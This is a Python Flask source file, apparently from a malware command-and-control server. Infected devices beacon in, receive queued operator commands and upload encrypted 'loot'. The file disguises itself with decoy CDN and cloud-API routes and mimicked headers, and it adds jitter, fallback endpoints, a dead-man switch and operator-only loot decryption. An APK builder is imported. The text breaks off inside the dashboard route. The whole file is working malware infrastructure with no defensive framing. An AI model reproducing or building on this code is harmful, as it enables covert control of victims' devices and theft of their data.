import uuid
import time
import hashlib
import logging
import json
import os
import base64
from datetime import datetime, timedelta

from flask import Flask, request, jsonify, g
from werkzeug.exceptions import HTTPException
from sqlalchemy.exc import SQLAlchemyError

from config import Config
from extensions import db, migrate, limiter, socketio
from crypto_layer import (
    encrypt_loot, decrypt_loot, encrypt_command, decrypt_loot_raw,
    encrypt_loot_raw,
    issue_loot_view_token, verify_loot_view_token,
    issue_operator_session, verify_operator_session,
    generate_dek, wrap_dek, unwrap_dek,
    pad_payload, attestation_binding,
)
from auth import (
    authenticate_device, require_operator, lock_device_for_update, ROLE_RANK,
)
from validation import (
    valid_device_id, valid_uuid4, valid_data_type,
    as_str, as_int, as_b64, as_bool, as_list_of_str, as_list_of_int,
)
from audit import audit
from models import (
    Device, DeviceDEKHistory, Loot, CommandQueue, ChunkSession, Operator,
    DeadmanState, DecryptJob, ProvisioningToken, WebAuthnCredential,
)
from models_ratchet import DeviceRatchetState, AttestationRecord
from routes import ROUTES, HEADERS
from routing import (
    negotiate_protocol, compute_beacon_interval,
    deadman_check, deadman_heartbeat, decoy_or_none, mimic_headers_for,
)
from merkle_audit import anchor_root, verify_anchor
from celery_app import decrypt_loot_task, cleanup_orphans_task

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger("C2-Server")


def _request_id():
    incoming = request.headers.get(HEADERS["request_id"], "")
    g.request_id = incoming if valid_uuid4(incoming) else str(uuid.uuid4())


def _enforce_tls():
    if not Config.REQUIRE_TLS:
        return None
    proto = request.headers.get("X-Forwarded-Proto", "")
    if proto == "https" or request.is_secure:
        return None
    return jsonify({"err": "tls_required"}), 403


def _headers(resp):
    resp.headers[HEADERS["request_id"]] = g.get("request_id", "")
    resp.headers["X-Content-Type-Options"] = "nosniff"
    resp.headers["X-Frame-Options"] = "DENY"
    resp.headers["Cache-Control"] = "no-store"
    resp.headers["Referrer-Policy"] = "no-referrer"
    if Config.REQUIRE_TLS:
        resp.headers["Strict-Transport-Security"] = (
            f"max-age={Config.HSTS_MAX_AGE}; includeSubDomains; preload"
        )
    profile = getattr(g, "mimic_profile", "")
    if profile:
        for k, v in mimic_headers_for(profile).items():
            if k not in resp.headers:
                resp.headers[k.title()] = v
    return resp


def _device_dek(device: Device) -> bytes:
    if device.wrapped_dek is None:
        from crypto_layer import _hkdf, KDF_DEK
        dek = _hkdf(Config.MASTER_KEY, salt=device.id.encode(),
                    info=KDF_DEK + f":{device.psk_epoch}".encode())
        device.wrapped_dek = wrap_dek(dek, device.id, device.dek_epoch)
        db.session.flush()
        return dek
    return unwrap_dek(device.wrapped_dek, device.id, device.dek_epoch)


def _resolve_dek_for_epoch(device: Device, epoch: int):
    if epoch == device.dek_epoch and device.wrapped_dek is not None:
        return unwrap_dek(device.wrapped_dek, device.id, device.dek_epoch)
    hist = DeviceDEKHistory.query.filter_by(
        device_id=device.id, epoch=epoch).first()
    if hist is None:
        return None
    return unwrap_dek(hist.wrapped_dek, device.id, hist.epoch)


def create_app() -> Flask:
    app = Flask(__name__)
    app.config.from_object(Config)

    db.init_app(app)
    migrate.init_app(app, db)
    limiter.init_app(app)
    socketio.init_app(app)

    app.before_request(_request_id)
    app.before_request(_enforce_tls)
    app.after_request(_headers)

    _register_routes(app)
    _register_decoys(app)
    _register_ws(app)
    _register_errors(app)

    from dashboard import dashboard_bp
    from provisioning import provisioning_bp
    app.register_blueprint(dashboard_bp)
    app.register_blueprint(provisioning_bp)

    @app.context_processor
    def _inject_config():
        return {"config": Config}

    try:
        from apk_builder import apk_builder_bp
        from dashboard_viewers import viewers_bp
        app.register_blueprint(apk_builder_bp)
        app.register_blueprint(viewers_bp)
    except Exception as _exc:
        logger.warning("extra blueprint registration skipped: %s", _exc)

    return app


def _register_decoys(app: Flask) -> None:

    @app.route("/", methods=["GET"])
    def _root():
        g.mimic_profile = "cdn"
        return jsonify({"status": "ok", "service": "static-assets"}), 200

    @app.route("/admin", methods=["GET", "POST"])
    def _admin():
        return jsonify({"err": "forbidden"}), 403

    @app.route("/api/v1/users", methods=["GET"])
    def _users():
        g.mimic_profile = "saas"
        return jsonify({"users": []}), 200

    @app.route("/api/v2/status", methods=["GET"])
    def _status():
        g.mimic_profile = "cloudapi"
        return jsonify({"status": "healthy", "region": "us-east-1"}), 200

    @app.route("/healthz", methods=["GET"])
    def _healthz():
        return jsonify({"status": "ok"}), 200

    @app.route("/metrics", methods=["GET"])
    def _metrics():
        return jsonify({"err": "forbidden"}), 403

    @app.route("/robots.txt", methods=["GET"])
    def _robots():
        return "User-agent: *\nDisallow: /\n", 200, \
            {"Content-Type": "text/plain"}

    @app.route("/.well-known/security.txt", methods=["GET"])
    def _sec():
        return ("Contact: mailto:security@example.com\n",
                200, {"Content-Type": "text/plain"})


def _register_routes(app: Flask) -> None:

    @app.route(ROUTES["health"], methods=["GET"])
    @limiter.limit("120/minute")
    def health():
        return jsonify({"status": "ok"}), 200

    @app.route(ROUTES["handshake"], methods=["POST"])
    @limiter.limit("60/minute")
    def handshake():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "handshake", "failure",
                  detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        data = request.get_json(silent=True) or {}
        client_versions = as_list_of_int(data.get("protocol_versions"),
                                         8, 0, 1000)
        if client_versions is None:
            return jsonify({"err": "invalid_versions"}), 400
        negotiated = negotiate_protocol(client_versions)
        if negotiated is None:
            return jsonify({"err": "no_common_protocol"}), 400

        caps = as_list_of_str(data.get("capabilities"), 64, 64)
        if caps is None:
            return jsonify({"err": "invalid_capabilities"}), 400

        device.protocol_version = negotiated
        device.capabilities = json.dumps(sorted(set(caps)))
        device.beacon_interval = compute_beacon_interval(device)
        device.last_seen = datetime.utcnow()

        attestation_blob = data.get("attestation")
        if Config.ATTESTATION_REQUIRED:
            blob = as_str(attestation_blob, 8192)
            nonce = as_str(data.get("attestation_nonce"), 128)
            if not blob or not nonce:
                audit(device.id, "device", "handshake", "failure",
                      detail="attestation_missing")
                db.session.commit()
                return jsonify({"err": "attestation_required"}), 403
            psk = request.headers.get(HEADERS["psk"], "")
            expected_binding = attestation_binding(psk, device.id,
                                                   nonce, blob.encode())
            presented_binding = request.headers.get(HEADERS["attestation"], "")
            import hmac as _hmac
            if not _hmac.compare_digest(expected_binding, presented_binding):
                audit(device.id, "device", "handshake", "failure",
                      detail="attestation_binding_failed")
                db.session.commit()
                return jsonify({"err": "attestation_invalid"}), 403
            device.attestation_blob = blob
            device.attestation_verified_at = datetime.utcnow()

        # Optional Double Ratchet bootstrap.
        server_dh_pub_b64 = None
        dh_pub_b64 = data.get("dh_pub")
        if dh_pub_b64:
            try:
                from cryptography.hazmat.primitives.asymmetric.x25519 import (
                    X25519PrivateKey, X25519PublicKey,
                )
                from cryptography.hazmat.primitives import serialization
                from ratchet_service import initialize_device_ratchet
                from crypto_layer import _hkdf

                device_dh_pub_bytes = base64.b64decode(dh_pub_b64)
                server_dh = X25519PrivateKey.generate()
                server_dh_pub_bytes = server_dh.public_key().public_bytes(
                    encoding=serialization.Encoding.Raw,
                    format=serialization.PublicFormat.Raw,
                )
                device_pub = X25519PublicKey.from_public_bytes(
                    device_dh_pub_bytes)
                dh_out = server_dh.exchange(device_pub)
                psk = request.headers.get(HEADERS["psk"], "")
                shared = _hkdf(
                    dh_out + psk.encode(),
                    salt=device.id.encode(),
                    info=b"c2-x3dh-v1",
                )
                dek = _device_dek(device)
                initialize_device_ratchet(
                    device, shared, device_dh_pub_bytes,
                    we_are_initiator=False, dek=dek,
                )
                server_dh_pub_b64 = base64.b64encode(
                    server_dh_pub_bytes).decode()
            except Exception as e:
                logger.warning("ratchet init skipped: %s", e)

        audit(device.id, "device", "handshake", "success",
              detail=f"proto={negotiated}")
        db.session.commit()

        response = {
            "protocol_version": negotiated,
            "beacon_interval": device.beacon_interval,
            "server_capabilities": [
                "command_result", "chunked_report", "compression",
                "error_channel", "padding", "deadman", "ratchet",
                "sealed_sender", "batch", "attestation", "async_decrypt",
            ],
            "jitter_pct": Config.BEACON_JITTER_PCT,
            "ratchet_seq": device.ratchet_srv2dev,
            "fallback_endpoints": Config.FALLBACK_ENDPOINTS,
            "pad_alignment": Config.PAD_ALIGNMENT,
        }
        if server_dh_pub_b64:
            response["server_dh_pub"] = server_dh_pub_b64
        return jsonify(response), 200

    @app.route(ROUTES["poll"], methods=["GET"])
    @limiter.limit("90/minute")
    def poll():
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "poll", "failure", detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        if deadman_check():
            audit(device.id, "device", "poll", "failure",
                  detail="deadman_fired")
            db.session.commit()
            return jsonify({"err": "gone"}), 410

        try:
            device = lock_device_for_update(device.id)
            if device is None:
                return jsonify({"err": "unauthorized"}), 401

            now = datetime.utcnow()
            device.last_seen = now
            dek = _device_dek(device)

            inflight = (
                CommandQueue.query.filter_by(
                    device_id=device.id, status="delivered")
                .filter(CommandQueue.expires_at > now)
                .order_by(CommandQueue.delivered_at.desc())
                .with_for_update().first()
            )
            if inflight is not None:
                payload = _encrypt_command_for_device(
                    device, dek, inflight.command,
                    inflight.delivery_id, inflight.command_id,
                    inflight.ratchet_seq,
                )
                payload = _maybe_pad(payload)
                db.session.commit()
                return jsonify({
                    "cmd": payload,
                    "delivery_id": inflight.delivery_id,
                    "command_id": inflight.command_id,
                    "ratchet_seq": inflight.ratchet_seq,
                    "beacon_interval": compute_beacon_interval(device),
                }), 200

            queued = (
                CommandQueue.query.filter_by(
                    device_id=device.id, status="queued")
                .order_by(CommandQueue.created_at.asc())
                .with_for_update().first()
            )
            if queued is not None:
                delivery_id = str(uuid.uuid4())
                seq = device.ratchet_srv2dev
                device.ratchet_srv2dev = seq + 1
                queued.status = "delivered"
                queued.delivery_id = delivery_id
                queued.delivered_at = now
                queued.ratchet_seq = seq
                queued.expires_at = now + timedelta(
                    seconds=Config.DELIVERY_TIMEOUT_SECONDS)
                cmd_text = queued.command
                command_id = queued.command_id
            else:
                delivery_id = str(uuid.uuid4())
                command_id = str(uuid.uuid4())
                seq = device.ratchet_srv2dev
                device.ratchet_srv2dev = seq + 1
                cmd_text = "SLEEP"

            payload = _encrypt_command_for_device(
                device, dek, cmd_text, delivery_id, command_id, seq)
            payload = _maybe_pad(payload)
            db.session.commit()
            return jsonify({
                "cmd": payload,
                "delivery_id": delivery_id,
                "command_id": command_id,
                "ratchet_seq": seq,
                "beacon_interval": compute_beacon_interval(device),
            }), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("poll: db error")
            return jsonify({"err": "internal_error"}), 500
        except Exception:
            db.session.rollback()
            logger.exception("poll: unexpected error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["ack"], methods=["POST"])
    @limiter.limit("180/minute")
    def ack():
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "ack", "failure", detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415

        body = request.get_json(silent=True) or {}
        delivery_id = body.get("delivery_id")
        command_id = body.get("command_id")
        result_status = as_str(body.get("result_status"), 32)
        result_blob = as_str(body.get("result"),
                             Config.MAX_COMMAND_RESULT_BYTES,
                             allow_empty=True)
        ratchet_seq = as_int(body.get("ratchet_seq"), 0, 2**31 - 1)

        if not valid_uuid4(delivery_id) or not valid_uuid4(command_id):
            return jsonify({"err": "invalid_ids"}), 400
        if ratchet_seq is None:
            return jsonify({"err": "invalid_ratchet_seq"}), 400

        try:
            device = lock_device_for_update(device.id)
            if device is None:
                return jsonify({"err": "unauthorized"}), 401

            row = (
                CommandQueue.query.filter_by(
                    device_id=device.id, delivery_id=delivery_id,
                    command_id=command_id,
                ).with_for_update().first()
            )
            if row is None:
                audit(device.id, "device", "ack", "failure",
                      detail="delivery_mismatch")
                db.session.commit()
                return jsonify({"err": "no_such_delivery"}), 409

            row.status = "acked"
            row.acked_at = datetime.utcnow()
            row.result_status = result_status or "ok"
            if result_blob:
                row.result_blob = result_blob[:Config.MAX_COMMAND_RESULT_BYTES]
            if ratchet_seq > device.ratchet_dev2srv:
                device.ratchet_dev2srv = ratchet_seq
            device.last_seen = datetime.utcnow()
            audit(device.id, "device", "ack", "success",
                  target=delivery_id, detail=f"result={row.result_status}")
            db.session.commit()
            return jsonify({"status": "acked"}), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("ack: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["report"], methods=["POST"])
    @limiter.limit("180/minute")
    def report():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "report", "failure",
                  detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        payload = request.get_json(silent=True)
        if not isinstance(payload, dict):
            return jsonify({"err": "invalid_json"}), 400

        blob = payload.get("data")
        data_type = payload.get("type", "generic_loot")
        compressed = as_bool(payload.get("compressed", False))
        if not valid_data_type(data_type):
            return jsonify({"err": "invalid_type"}), 400
        if not isinstance(blob, str) or not blob:
            return jsonify({"err": "invalid_payload"}), 400
        if len(blob) > Config.MAX_LOOT_BYTES * 2:
            return jsonify({"err": "payload_too_large"}), 413
        if compressed is None:
            return jsonify({"err": "invalid_compressed_flag"}), 400

        try:
            device = lock_device_for_update(device.id)
            if device is None:
                return jsonify({"err": "unauthorized"}), 401
            dek = _device_dek(device)
            raw = decrypt_loot_raw(dek, device.id, blob)
            if raw is None:
                audit(device.id, "device", "report", "failure",
                      detail="decrypt_failed")
                db.session.commit()
                return jsonify({"err": "decryption_failed"}), 400

            if compressed:
                try:
                    import zstandard as zstd
                    raw = zstd.ZstdDecompressor().decompress(
                        base64.b64decode(raw))
                except Exception:
                    return jsonify({"err": "decompress_failed"}), 400

            size = len(raw)
            if size > Config.MAX_LOOT_BYTES:
                return jsonify({"err": "payload_too_large"}), 413

            digest = hashlib.sha256(raw).hexdigest()
            loot = Loot(
                device_id=device.id, data_type=data_type, ciphertext=blob,
                content_sha256=digest, size_bytes=size,
                dek_epoch=device.dek_epoch, compressed=compressed,
            )
            device.last_seen = datetime.utcnow()
            db.session.add(loot)
            audit(device.id, "device", "report", "success",
                  target=data_type, detail=f"size={size}")
            db.session.commit()
            return jsonify({"status": "received"}), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("report: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["chunk_begin"], methods=["POST"])
    @limiter.limit("60/minute")
    def chunk_begin():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "chunk_begin", "failure",
                  detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        data = request.get_json(silent=True) or {}
        data_type = data.get("type", "generic_loot")
        total_size = as_int(data.get("total_size"), 1, Config.MAX_LOOT_BYTES)
        compressed = as_bool(data.get("compressed", False))
        if not valid_data_type(data_type) or total_size is None \
                or compressed is None:
            return jsonify({"err": "invalid_params"}), 400

        session_id = str(uuid.uuid4())
        now = datetime.utcnow()
        os.makedirs(Config.CHUNK_ROOT, exist_ok=True)
        buffer_path = os.path.join(Config.CHUNK_ROOT, f"{session_id}.bin")
        cs = ChunkSession(
            id=session_id, device_id=device.id, data_type=data_type,
            total_size=total_size, received_size=0, status="open",
            created_at=now,
            expires_at=now + timedelta(seconds=Config.CHUNK_SESSION_TTL),
            buffer_path=buffer_path, compressed=compressed,
        )
        db.session.add(cs)
        audit(device.id, "device", "chunk_begin", "success",
              target=session_id, detail=f"size={total_size}")
        db.session.commit()
        return jsonify({
            "session_id": session_id,
            "chunk_size": Config.CHUNK_SIZE_BYTES,
            "expires_in": Config.CHUNK_SESSION_TTL,
        }), 200

    @app.route(ROUTES["chunk_append"], methods=["POST"])
    @limiter.limit("1200/minute")
    def chunk_append():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            return jsonify({"err": "unauthorized"}), 401

        data = request.get_json(silent=True) or {}
        session_id = data.get("session_id", "")
        seq = as_int(data.get("seq"), 0, 10_000_000)
        chunk_b64 = as_b64(data.get("chunk"), Config.CHUNK_SIZE_BYTES * 2)
        if not valid_uuid4(session_id) or seq is None or chunk_b64 is None:
            return jsonify({"err": "invalid_params"}), 400

        try:
            cs = (ChunkSession.query.filter_by(id=session_id)
                  .with_for_update().first())
            if cs is None or cs.device_id != device.id \
                    or cs.status != "open":
                return jsonify({"err": "no_such_session"}), 404
            if cs.expires_at and cs.expires_at < datetime.utcnow():
                if cs.buffer_path and os.path.exists(cs.buffer_path):
                    try:
                        os.unlink(cs.buffer_path)
                    except OSError:
                        pass
                cs.status = "aborted"
                db.session.commit()
                return jsonify({"err": "session_expired"}), 410

            expected_seq = cs.received_size // Config.CHUNK_SIZE_BYTES
            if seq < expected_seq:
                return jsonify({"status": "duplicate",
                                "received": cs.received_size}), 200
            if seq > expected_seq:
                return jsonify({"err": "out_of_order",
                                "expected": expected_seq}), 409

            raw = base64.b64decode(chunk_b64)
            if cs.received_size + len(raw) > cs.total_size:
                return jsonify({"err": "overflow"}), 413

            os.makedirs(os.path.dirname(cs.buffer_path), exist_ok=True)
            with open(cs.buffer_path, "ab") as f:
                f.write(raw)
            cs.received_size += len(raw)
            device = lock_device_for_update(device.id)
            if device:
                device.last_seen = datetime.utcnow()
            db.session.commit()
            return jsonify({"status": "appended",
                            "received": cs.received_size}), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("chunk_append: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["chunk_commit"], methods=["POST"])
    @limiter.limit("60/minute")
    def chunk_commit():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            return jsonify({"err": "unauthorized"}), 401

        data = request.get_json(silent=True) or {}
        session_id = data.get("session_id", "")
        if not valid_uuid4(session_id):
            return jsonify({"err": "invalid_session"}), 400

        try:
            cs = (ChunkSession.query.filter_by(id=session_id)
                  .with_for_update().first())
            if cs is None or cs.device_id != device.id \
                    or cs.status != "open":
                return jsonify({"err": "no_such_session"}), 404
            if cs.received_size != cs.total_size:
                return jsonify({"err": "incomplete",
                                "received": cs.received_size,
                                "expected": cs.total_size}), 409

            with open(cs.buffer_path, "rb") as f:
                raw = f.read()
            try:
                os.unlink(cs.buffer_path)
            except OSError:
                pass

            device = lock_device_for_update(device.id)
            if device is None:
                return jsonify({"err": "unauthorized"}), 401
            dek = _device_dek(device)
            plaintext_bytes = decrypt_loot_raw(dek, device.id, raw.decode())
            if plaintext_bytes is None:
                cs.status = "aborted"
                audit(device.id, "device", "chunk_commit", "failure",
                      target=session_id, detail="decrypt_failed")
                db.session.commit()
                return jsonify({"err": "decryption_failed"}), 400

            if cs.compressed:
                try:
                    import zstandard as zstd
                    plaintext_bytes = zstd.ZstdDecompressor().decompress(
                        base64.b64decode(plaintext_bytes)
                    )
                except Exception:
                    cs.status = "aborted"
                    db.session.commit()
                    return jsonify({"err": "decompress_failed"}), 400

            digest = hashlib.sha256(plaintext_bytes).hexdigest()
            loot = Loot(
                device_id=device.id, data_type=cs.data_type,
                ciphertext=raw.decode(), content_sha256=digest,
                size_bytes=len(plaintext_bytes), dek_epoch=device.dek_epoch,
                compressed=cs.compressed,
            )
            cs.status = "committed"
            db.session.add(loot)
            audit(device.id, "device", "chunk_commit", "success",
                  target=session_id, detail=f"size={len(plaintext_bytes)}")
            db.session.commit()
            return jsonify({"status": "committed",
                            "loot_size": len(plaintext_bytes)}), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("chunk_commit: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["chunk_abort"], methods=["POST"])
    @limiter.limit("60/minute")
    def chunk_abort():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            return jsonify({"err": "unauthorized"}), 401
        data = request.get_json(silent=True) or {}
        session_id = data.get("session_id", "")
        if not valid_uuid4(session_id):
            return jsonify({"err": "invalid_session"}), 400
        cs = db.session.get(ChunkSession, session_id)
        if cs is None or cs.device_id != device.id:
            return jsonify({"err": "no_such_session"}), 404
        if cs.buffer_path and os.path.exists(cs.buffer_path):
            try:
                os.unlink(cs.buffer_path)
            except OSError:
                pass
        cs.status = "aborted"
        db.session.commit()
        audit(device.id, "device", "chunk_abort", "success",
              target=session_id)
        return jsonify({"status": "aborted"}), 200

    @app.route(ROUTES["batch"], methods=["POST"])
    @limiter.limit("60/minute")
    def batch():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            audit("unknown", "device", "batch", "failure",
                  detail="auth_failed")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        payload = request.get_json(silent=True)
        if not isinstance(payload, dict):
            return jsonify({"err": "invalid_json"}), 400
        ops = payload.get("ops", [])
        if not isinstance(ops, list) or len(ops) > Config.MAX_BATCH_OPS:
            return jsonify({"err": "invalid_batch"}), 400

        from batch_handler import BatchProcessor
        processor = BatchProcessor(device)
        ok, results = processor.process(ops)
        if not ok:
            db.session.rollback()
            return jsonify({"err": "batch_failed", "results": results}), 400
        audit(device.id, "device", "batch", "success",
              detail=f"ops={len(ops)}")
        db.session.commit()
        return jsonify({"status": "batched", "results": results}), 200

    @app.route(ROUTES["attest"], methods=["POST"])
    @limiter.limit("10/minute")
    def attest():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        device = authenticate_device()
        if device is None:
            return jsonify({"err": "unauthorized"}), 401
        data = request.get_json(silent=True) or {}
        blob = as_str(data.get("attestation"), 8192)
        nonce = as_str(data.get("attestation_nonce"), 128)
        if not blob or not nonce:
            return jsonify({"err": "invalid_attestation"}), 400
        psk = request.headers.get(HEADERS["psk"], "")
        expected = attestation_binding(psk, device.id, nonce, blob.encode())
        presented = request.headers.get(HEADERS["attestation"], "")
        import hmac as _hmac
        if not _hmac.compare_digest(expected, presented):
            return jsonify({"err": "attestation_invalid"}), 403
        device.attestation_blob = blob
        device.attestation_verified_at = datetime.utcnow()
        audit(device.id, "device", "attest", "success")
        db.session.commit()
        return jsonify({"status": "ok"}), 200

    @app.route(ROUTES["operator_login"], methods=["POST"])
    @limiter.limit("15/minute")
    def operator_login():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        data = request.get_json(silent=True) or {}
        username = as_str(data.get("username"), 64)
        raw_key = as_str(data.get("key"), 256)
        if not username or not raw_key:
            return jsonify({"err": "invalid_credentials"}), 400

        op = Operator.query.filter_by(username=username, active=True).first()
        if op is None or not op.verify_key(raw_key):
            audit(username, "operator", "login", "failure")
            db.session.commit()
            return jsonify({"err": "unauthorized"}), 401

        if op.key_expires_at and op.key_expires_at < datetime.utcnow():
            audit(username, "operator", "login", "failure",
                  detail="key_expired")
            db.session.commit()
            return jsonify({"err": "key_expired"}), 401

        now = int(time.time())
        token = issue_operator_session(Config.MASTER_KEY, op.username,
                                        op.role,
                                        Config.OPERATOR_SESSION_TTL, now)
        op.last_used_at = datetime.utcnow()
        audit(op.username, "operator", "login", "success")
        db.session.commit()
        return jsonify({
            "session": token, "role": op.role,
            "expires_in": Config.OPERATOR_SESSION_TTL,
        }), 200

    @app.route(ROUTES["set_command"], methods=["POST"])
    @limiter.limit("60/minute")
    @require_operator("operator")
    def set_command():
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        op = g.operator
        data = request.get_json(silent=True)
        if not isinstance(data, dict):
            return jsonify({"err": "invalid_json"}), 400

        device_id = data.get("device_id")
        command = as_str(data.get("command"), Config.MAX_COMMAND_LEN)
        if not valid_device_id(device_id) or command is None:
            return jsonify({"err": "missing_params"}), 400

        try:
            device = lock_device_for_update(device_id)
            if device is None:
                audit(op.username, "operator", "set_command", "failure",
                      target=device_id, detail="device_not_found")
                db.session.commit()
                return jsonify({"err": "device_not_found"}), 404

            depth = CommandQueue.query.filter_by(
                device_id=device_id, status="queued").count()
            if depth >= Config.MAX_QUEUE_DEPTH:
                audit(op.username, "operator", "set_command", "failure",
                      target=device_id, detail="queue_full")
                db.session.commit()
                return jsonify({"err": "queue_full"}), 429

            entry = CommandQueue(
                device_id=device_id, command_id=str(uuid.uuid4()),
                command=command, status="queued",
            )
            db.session.add(entry)
            audit(op.username, "operator", "set_command", "success",
                  target=device_id, detail=f"len={len(command)}")
            db.session.commit()
            return jsonify({"status": "command_queued",
                            "command_id": entry.command_id}), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("set_command: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["view_loot"], methods=["GET"])
    @limiter.limit("90/minute")
    @require_operator("viewer")
    def view_loot():
        op = g.operator
        device_id = request.args.get("device_id", "")
        if not valid_device_id(device_id):
            return jsonify({"err": "invalid_device_id"}), 400

        limit = as_int(request.args.get("limit", 50), 1, Config.MAX_PAGE_SIZE)
        if limit is None:
            return jsonify({"err": "invalid_limit"}), 400

        cursor_ts = request.args.get("cursor_ts", "")
        cursor_id = as_int(request.args.get("cursor_id", 0), 0, 2**63 - 1)

        try:
            q = Loot.query.filter_by(device_id=device_id)
            if cursor_ts and cursor_id:
                try:
                    ts_dt = datetime.fromisoformat(cursor_ts)
                except ValueError:
                    return jsonify({"err": "invalid_cursor_ts"}), 400
                q = q.filter(
                    db.or_(
                        Loot.timestamp < ts_dt,
                        db.and_(Loot.timestamp == ts_dt,
                                Loot.id < cursor_id),
                    )
                )
            q = q.order_by(Loot.timestamp.desc(),
                           Loot.id.desc()).limit(limit + 1)
            rows = q.all()
            has_more = len(rows) > limit
            rows = rows[:limit]

            results = [{
                "id": l.id, "type": l.data_type, "size": l.size_bytes,
                "sha256": l.content_sha256, "dek_epoch": l.dek_epoch,
                "compressed": l.compressed,
                "time": l.timestamp.isoformat() if l.timestamp else None,
            } for l in rows]

            next_cursor = None
            if has_more and rows:
                last = rows[-1]
                next_cursor = {
                    "cursor_ts": last.timestamp.isoformat()
                    if last.timestamp else "",
                    "cursor_id": last.id,
                }

            audit(op.username, "operator", "view_loot", "success",
                  target=device_id, detail=f"count={len(results)}")
            db.session.commit()
            return jsonify({
                "limit": limit, "count": len(results),
                "next_cursor": next_cursor, "results": results,
            }), 200
        except SQLAlchemyError:
            db.session.rollback()
            logger.exception("view_loot: db error")
            return jsonify({"err": "internal_error"}), 500

    @app.route(ROUTES["request_decrypt"], methods=["POST"])
    @limiter.limit("15/minute")
    @require_operator("operator")
    def request_decrypt():
        op = g.operator
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        data = request.get_json(silent=True) or {}
        loot_id = as_int(data.get("loot_id"), 1, 2**31 - 1)
        if loot_id is None:
            return jsonify({"err": "invalid_loot_id"}), 400

        row = db.session.get(Loot, loot_id)
        if row is None:
            return jsonify({"err": "not_found"}), 404

        job_id = str(uuid.uuid4())
        job = DecryptJob(id=job_id, operator=op.username, loot_id=loot_id,
                         status="pending", created_at=datetime.utcnow())
        db.session.add(job)
        audit(op.username, "operator", "request_decrypt", "success",
              target=str(loot_id), detail=f"job={job_id}")
        db.session.commit()

        try:
            decrypt_loot_task.apply_async(args=[loot_id], task_id=job_id)
        except Exception:
            result = decrypt_loot_task(loot_id)
            job.status = "complete" if result.get("integrity_ok") else "failed"
            job.completed_at = datetime.utcnow()
            if "err" in result:
                job.error = result["err"][:255]
            db.session.commit()

        return jsonify({
            "job_id": job_id, "status": "pending",
            "poll_url": ROUTES["decrypt_status"] + f"?job_id={job_id}",
        }), 202

    @app.route(ROUTES["decrypt_status"], methods=["GET"])
    @limiter.limit("120/minute")
    @require_operator("operator")
    def decrypt_status():
        op = g.operator
        job_id = request.args.get("job_id", "")
        if not valid_uuid4(job_id):
            return jsonify({"err": "invalid_job_id"}), 400
        job = db.session.get(DecryptJob, job_id)
        if job is None or job.operator != op.username:
            return jsonify({"err": "not_found"}), 404

        try:
            from celery.result import AsyncResult
            res = AsyncResult(job_id)
            if res.ready():
                result = res.result or {}
                if job.status == "pending":
                    job.status = "complete" if result.get("integrity_ok") \
                        else "failed"
                    job.completed_at = datetime.utcnow()
                    if "err" in result:
                        job.error = result["err"][:255]
                    db.session.commit()
                view_token = None
                if result.get("integrity_ok"):
                    now = int(time.time())
                    view_token = issue_loot_view_token(
                        Config.MASTER_KEY, op.username, job.loot_id,
                        Config.LOOT_VIEW_TTL_SECONDS, now,
                    )
                return jsonify({
                    "job_id": job_id, "status": job.status,
                    "content": result.get("content"),
                    "integrity_ok": result.get("integrity_ok", False),
                    "view_token": view_token,
                    "expires_in": Config.LOOT_VIEW_TTL_SECONDS,
                }), 200
        except Exception:
            pass
        return jsonify({"job_id": job_id, "status": "pending"}), 202

    @app.route(ROUTES["dashboard"], methods=["GET"])
    @limiter.limit("30/minute")
    @require_operator("viewer")
    def dashboard():
        op = g.operator
        now = datetime.utcnow()
        online_cutoff = now - timedelta(
            seconds=Config.DELIVERY_TIMEOUT_SECONDS * 2)
        devices_total = Device.query.count()
        devices_active = Device.query.filter_by(status="active").count()
        devices_online = Device.query.filter(
            Device.last_seen >= online_cutoff).count()
        loot_total = Loot.query.count()
        loot_bytes = db.session.query(
            db.func.coalesce(db.func.sum(Loot.size_bytes), 0)).scalar()
        queued = CommandQueue.query.filter_by(status="queued").count()
        inflight = CommandQueue.query.filter_by(status="delivered").count()
        chunk_open = ChunkSession.query.filter_by(status="open").count()
